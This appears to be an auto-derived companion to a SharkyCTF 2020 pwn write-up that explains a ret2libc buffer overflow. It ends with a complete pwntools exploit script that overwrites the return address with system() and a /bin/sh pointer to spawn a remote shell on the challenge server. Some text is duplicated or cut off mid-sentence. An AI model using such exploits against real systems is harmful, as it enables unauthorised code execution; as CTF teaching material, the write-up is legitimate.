# Give Away 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5B45711EA14E112`
> Repository: apoirrier/CTFs-writeups
> Original path: SharkyCTF2020/Pwn/GiveAway1.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/SharkyCTF2020/Pwn/GiveAway1.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** SharkyCTF 2020
**Difficulty:** 

## Description

For this one we are given both a library and the executable. Let's dissasemble the executable with Ghidra. By executing the program, we see that FUN_000104c0 is printf and FUN_000104c8 is fgets called with stdin. So once again, this is a buffer overflow. We'll want to spawn a shell, and a good way to do this is to call system with /bin/sh as argument. This kind of exploit is a ret2lib exploit.

## Concept

Reproduce the documented solution for Give Away 1 and recover the flag.

## Objective

Reproduce the documented solution for Give Away 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- Go to system
- Go to system (command 2)
- Find where the argument goes
- Find address of /bin/sh

## Tools

netcat, python, pwntools, gdb, strings, ghidra

## Phases

### analysis: Go to system

First we need to extract the given system address. Then locally I find the offset with gdb. This is the same technique as the one used in GiveAway0, so I won't put it here again. Using gdb I check that I do reach system.

```python
sh = remote("sharkyctf.xyz", 20334)

print(sh.recvuntil("Give away: "))
system_string = sh.recvline().decode()
print(system_string)
system = int(system_string, 16)
```

### analysis: Go to system (command 2)

First we need to extract the given system address. Then locally I find the offset with gdb. This is the same technique as the one used in GiveAway0, so I won't put it here again. Using gdb I check that I do reach system.

```python
OFFSET = 36
```

### analysis: Find where the argument goes

With gdb, I disassemble system in the library. The argument seems to be fetched at 0x10(%esp): it is passed on the stack. Therefore my payload will be: But doing this will not work, as the stack needs to be 16-bytes aligned, so I need to add dummy 4 bytes before the argument.

Documented artifact:
0x0003d200 :     sub    $0xc,%esp
0x0003d203 :     mov    0x10(%esp),%eax
0x0003d207 :     call   0x13737d
0x0003d20c :    add    $0x19adf4,%edx
0x0003d212 :    test   %eax,%eax
0x0003d214 :    je     0x3d220 
0x0003d216 :    add    $0xc,%esp
0x0003d219 :    jmp    0x3cce0
0x0003d21e :    xchg   %ax,%ax
0x0003d220 :    lea    -0x59f29(%edx),%eax
0x0003d226 :    call   0x3cce0
0x0003d22b :    test   %eax,%eax
0x0003d22d :    sete   %al
0x0003d230 :    add    $0xc,%esp
0x0003d233 :    movzbl %al,%eax
0x0003d236 :    ret

**Expected:** fill_buffer + addr_system + addr_bin_sh

### analysis: Find address of /bin/sh

I find a copy of the /bin/sh string using: This gives me the address 0x17e0cf for the string. With gdb, I find 0x3d200 for system.

```bash
strings -a -t x libc.so.6 | grep /bin/sh
```

### exploitation: Exploit

We can finally build the exploit. Flag:

```python
sh = remote("sharkyctf.xyz", 20334)

print(sh.recvuntil("Give away: "))
system_string = sh.recvline().decode()
print(system_string)
system = int(system_string, 16)

OFFSET = 36
bin_sh = system + 0x17e0cf - 0x3d200

payload = b'A'*OFFSET + p32(system) + p32(0) + p32(bin_sh)
print(payload)
sh.sendline(payload)
sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `SharkyCTF2020/Pwn/GiveAway1.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/SharkyCTF2020/Pwn/GiveAway1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
